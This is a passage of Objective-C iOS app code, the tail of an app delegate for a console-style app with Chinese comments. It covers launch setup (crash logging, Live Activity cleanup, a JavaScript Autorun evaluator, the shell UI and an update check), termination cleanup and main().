    RYInstallCrashLogger();          // 第一件事：装崩溃捕获（后面任何崩溃都留证据）
    [[RYResourcePackManager shared] ensureBuiltinPacks];   // V2.6.0：生成内置资源包

    // 清掉"上次进程被强杀"残留的灵动岛：强杀不会给我们任何回调，只能在下次启动补刀
    int32_t swept = ryLiveActivitySweep();
    if (swept > 0) NSLog(@"[LiveActivity] 启动时清掉 %d 个残留活动", (int)swept);
    int32_t sweptR = ryRemoteLiveActivitySweep();
    if (sweptR > 0) NSLog(@"[RemoteLiveActivity] 启动时清掉 %d 个残留活动", (int)sweptR);

    // Autorun 执行器提前注册：这样面板直接点「启动」也能工作（不必先跑过一段 JS）
    RYAutorunSetEval(^NSString*(NSString *js){ return RYAutorunRunCapture(js); });
    _window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    // 新外壳：左侧栏三板块（终端 / Autorun / 设置）；旧界面从「设置 → 经典界面」进入
    RYShellVC *shell = [[RYShellVC alloc] init];
    _window.rootViewController = shell;
    [_window makeKeyAndVisible];

    // V2.6.3：每次启动检查一次软件更新（延迟 1.5s 让 UI 先稳定），有更新弹顶部液态玻璃横幅
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(1.5 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        [RYUpdateChecker checkWithCompletion:^(RYUpdateInfo *info, NSString *error) {
            if (!info || !info.hasUpdate) return;   // 检查失败/无更新 → 静默，不打扰
            RYShowUpdateBannerIfNeeded(shell, info);
        }];
    });
    return YES;
}

// 正常终止（系统回收 / 用户主动退出 App）：保活 + 灵动岛一起收掉。
// 注意：从后台把 App **划掉**属于强杀（SIGKILL），这里不会触发 —— 那种情况靠
//       下次启动的 ryLiveActivitySweep() 兜底，另外活动的 staleDate 也会让它自动变陈旧。
- (void)applicationWillTerminate:(UIApplication *)application {
    @try {
        ryLiveActivityStop();
        ryRemoteLiveActivityStop();
        [[RYKeepAlive shared] end];
        NSLog(@"[RyConsole] willTerminate：保活与实时活动已收尾");
    } @catch (NSException *e) {
        NSLog(@"[RyConsole] willTerminate 异常（已吞）: %@", e.reason);
    }
}
@end

int main(int argc, char *argv[]) {
    @autoreleasepool { return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class])); }
}
